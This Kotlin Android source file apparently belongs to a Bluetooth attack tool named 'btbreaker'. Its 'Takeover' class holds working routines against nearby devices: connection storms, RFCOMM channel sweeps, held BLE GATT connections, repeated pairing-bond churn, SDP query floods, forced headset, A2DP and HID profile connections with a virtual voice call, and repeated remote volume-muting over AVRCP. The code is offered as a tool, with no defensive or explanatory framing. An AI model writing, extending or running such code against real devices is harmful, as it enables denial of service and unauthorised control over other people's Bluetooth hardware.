package com.venice.btbreaker

import android.annotation.SuppressLint
import android.bluetooth.BluetoothA2dp
import android.bluetooth.BluetoothAvrcpController
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothGatt
import android.bluetooth.BluetoothGattCallback
import android.bluetooth.BluetoothHeadset
import android.bluetooth.BluetoothHidHost
import android.bluetooth.BluetoothManager
import android.bluetooth.BluetoothProfile
import android.bluetooth.BluetoothSocket
import android.content.Context
import android.os.Build
import kotlinx.coroutines.CompletableDeferred
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlinx.coroutines.withContext
import kotlinx.coroutines.withTimeoutOrNull
import java.util.UUID
import kotlin.coroutines.resume

class Takeover(private val ctx: Context) {

    companion object {
        val SPP: UUID = UUID.fromString("00001101-0000-1000-8000-00805F9B34FB")
        val HFP: UUID = UUID.fromString("0000111E-0000-1000-8000-00805F9B34FB")
        val PBAP: UUID = UUID.fromString("0000112F-0000-1000-8000-00805F9B34FB")
        val MAP: UUID = UUID.fromString("00001132-0000-1000-8000-00805F9B34FB")
        val OPP: UUID = UUID.fromString("00001105-0000-1000-8000-00805F9B34FB")
        private const val MAX_HOLDS = 8
    }

    private val holds = HashMap<String, BluetoothGatt>()
    private val adapter get() =
        (ctx.getSystemService(Context.BLUETOOTH_SERVICE) as BluetoothManager).adapter

    // ------------------------------------------------------------- page

    @SuppressLint("MissingPermission")
    suspend fun page(device: BluetoothDevice, worker: RadioWorker, priority: Int = RadioWorker.P_PREEMPT): LinkResult =
        worker.run(priority) {
            val socket = runCatching { device.createInsecureRfcommSocketToServiceRecord(SPP) }.getOrNull()
                ?: return@run LinkResult.Refused(-2)

            val job = withContext(Dispatchers.IO) {
                withTimeoutOrNull(2_400) { runCatching { socket.connect() } }
            }
            val result = when {
                job == null -> { runCatching { socket.close() }; LinkResult.Timeout }
                job.isSuccess -> LinkResult.Ok("rfcomm")
                else -> LinkProbe.classify(job.exceptionOrNull() ?: Throwable())
            }
            if (!result.isOk) runCatching { socket.close() }
            result
        }

    suspend fun pageStorm(device: BluetoothDevice, worker: RadioWorker, bursts: Int = 3): LinkResult {
        var last: LinkResult = LinkResult.Timeout
        for (i in 0 until bursts) {
            last = page(device, worker)
            if (last.isOk) return last
            if (i == 0) delay(60) else delay(140L * i)
        }
        return last
    }

    // ------------------------------------------------------------- rfcomm

    @SuppressLint("MissingPermission")
    suspend fun rfcommSweep(device: BluetoothDevice, worker: RadioWorker, channels: IntRange = 1..12): LinkResult {
        for (ch in channels) {
            val r = worker.run(RadioWorker.P_NORMAL) {
                val s = runCatching {
                    val m = device.javaClass.getMethod("createRfcommSocket", Int::class.javaPrimitiveType)
                    m.invoke(device, ch) as BluetoothSocket
                }.getOrNull() ?: return@run null

                val job = withContext(Dispatchers.IO) {
                    withTimeoutOrNull(1_800) { runCatching { s.connect() } }
                }
                if (job?.isSuccess == true) LinkResult.Ok("ch$ch")
                else { runCatching { s.close() }; null }
            }
            if (r != null) return r
        }
        return LinkResult.Timeout
    }

    // ------------------------------------------------------------- gatt

    @SuppressLint("MissingPermission")
    suspend fun gattProbe(device: BluetoothDevice, worker: RadioWorker, hold: Boolean = true): LinkResult {
        val gate = CompletableDeferred<LinkResult>()
        var gatt: BluetoothGatt? = null

        worker.run(RadioWorker.P_NORMAL) {
            gatt = device.connectGatt(ctx, false, object : BluetoothGattCallback() {
                override fun onConnectionStateChange(g: BluetoothGatt, status: Int, newState: Int) {
                    if (newState == BluetoothProfile.STATE_CONNECTED) {
                        runCatching { g.refresh() }
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            runCatching { g.requestConnectionPriority(BluetoothGatt.CONNECTION_PRIORITY_HIGH) }
                            runCatching { g.setPreferredPhy(BluetoothDevice.PHY_LE_2M, BluetoothDevice.PHY_LE_2M, 0) }
                        }
                        runCatching { g.discoverServices() }
                    } else {
                        gate.complete(LinkProbe.classifyGatt(status))
                    }
                }

                override fun onServicesDiscovered(g: BluetoothGatt, status: Int) {
                    var chars = 0
                    g.services.forEach { svc -> svc.characteristics.forEach { c ->
                        chars++
                        runCatching { g.setCharacteristicNotification(c, true) }
                    } }
                    gate.complete(LinkResult.Ok("${g.services.size}svc/${chars}ch"))
                }
            }, BluetoothDevice.TRANSPORT_LE)
        }

        val result = withTimeoutOrNull(5_000) { gate.await() } ?: LinkResult.Timeout
        val g = gatt

        if (result.isOk && hold && g != null) {
            if (holds.size >= MAX_HOLDS) holds.keys.firstOrNull()?.let { releaseHold(it) }
            holds[device.address]?.let { runCatching { it.close() } }
            holds[device.address] = g
        } else if (g != null) {
            worker.run(RadioWorker.P_IDLE) {
                runCatching { g.disconnect() }
                runCatching { g.close() }
            }
        }
        return result
    }

    fun releaseHold(mac: String) {
        holds.remove(mac)?.let { g ->
            runCatching { g.disconnect() }
            runCatching { g.close() }
        }
    }

    fun releaseAll() {
        holds.keys.toList().forEach { releaseHold(it) }
    }

    // ------------------------------------------------------------- bond

    @SuppressLint("MissingPermission")
    suspend fun bondChurn(device: BluetoothDevice, worker: RadioWorker, cycles: Int = 3): LinkResult {
        var reached = 0
        for (i in 0 until cycles) {
            val bonding = worker.run(RadioWorker.P_NORMAL) {
                val ok = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                    runCatching {
                        device.createBond(if (i % 2 == 0) BluetoothDevice.TRANSPORT_BR_EDR else BluetoothDevice.TRANSPORT_LE)
                    }.getOrDefault(false)
                } else {
                    runCatching { device.createBond() }.getOrDefault(false)
                }
                if (!ok) false else withTimeoutOrNull(3_000) {
                    while (device.bondState != BluetoothDevice.BOND_BONDING) delay(35)
                    true
                } == true
            }
            if (bonding) {
                reached++
                page(device, worker)
            }

            worker.run(RadioWorker.P_NORMAL) {
                runCatching { device.cancelBondProcess() }
                if (i < cycles - 1) {
                    withTimeoutOrNull(1_000) {
                        while (device.bondState == BluetoothDevice.BOND_BONDING) delay(35)
                    }
                    runCatching { device.removeBond() }
                    delay(120)
                }
            }
        }
        return if (reached > 0) LinkResult.Ok("bonding x$reached") else LinkResult.Rejected
    }

    // ------------------------------------------------------------- sdp

    suspend fun sdpFlood(device: BluetoothDevice, worker: RadioWorker, bursts: Int = 5): LinkResult =
        worker.run(RadioWorker.P_NORMAL) {
            var n = 0
            repeat(bursts) {
                runCatching { device.fetchUuidsWithSdp() }
                n++
                delay(180)
            }
            LinkResult.Ok("sdp x$n")
        }

    // ------------------------------------------------------------- saturation

    @SuppressLint("MissingPermission")
    suspend fun saturate(device: BluetoothDevice, worker: RadioWorker, profiles: List<Int>): LinkResult {
        val opened = mutableListOf<Pair<Int, BluetoothProfile>>()
        var held = 0

        for (p in profiles) {
            val proxy = withTimeoutOrNull(3_000) { openProxy(p) } ?: continue
            opened += p to proxy

            val ok = runCatching {
                when (proxy) {
                    is BluetoothHeadset -> {
                        proxy.connect(device)
                        if (p == BluetoothProfile.HEADSET && Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                            runCatching { proxy.startScoUsingVirtualVoiceCall() }
                        }
                        true
                    }
                    is BluetoothA2dp -> proxy.connect(device)
                    is BluetoothHidHost -> proxy.connect(device)
                    else -> false
                }
            }.getOrDefault(false)
            if (ok) held++
        }

        if (held > 0) delay(2_200)
        opened.forEach { (id, p) -> runCatching { adapter.closeProfileProxy(id, p) } }

        return if (held > 0) LinkResult.Ok("slots x$held") else LinkResult.Refused(-2)
    }

    private suspend fun openProxy(profile: Int): BluetoothProfile? = suspendCancellableCoroutine { cont ->
        val listener = object : BluetoothProfile.ServiceListener {
            override fun onServiceConnected(id: Int, p: BluetoothProfile) {
                if (cont.isActive) cont.resume(p)
            }
            override fun onServiceDisconnected(id: Int) {
                if (cont.isActive) cont.resume(null)
            }
        }
        if (!runCatching { adapter.getProfileProxy(ctx, listener, profile) }.getOrDefault(false)) {
            cont.resume(null)
        }
    }

    // ------------------------------------------------------------- avrcp

    @SuppressLint("MissingPermission")
    suspend fun avrcpHammer(device: BluetoothDevice): LinkResult {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return LinkResult.Unsupported
        val proxy = withTimeoutOrNull(3_000) { openProxy(BluetoothProfile.AVRCP_CONTROLLER) }
            as? BluetoothAvrcpController ?: return LinkResult.Unsupported
        return try {
            repeat(3) {
                runCatching { proxy.setAbsoluteVolume(device, 0) }
                delay(220)
            }
            LinkResult.Ok("avrcp vol0")
        } finally {
            runCatching { adapter.closeProfileProxy(BluetoothProfile.AVRCP_CONTROLLER, proxy) }
        }
    }
}
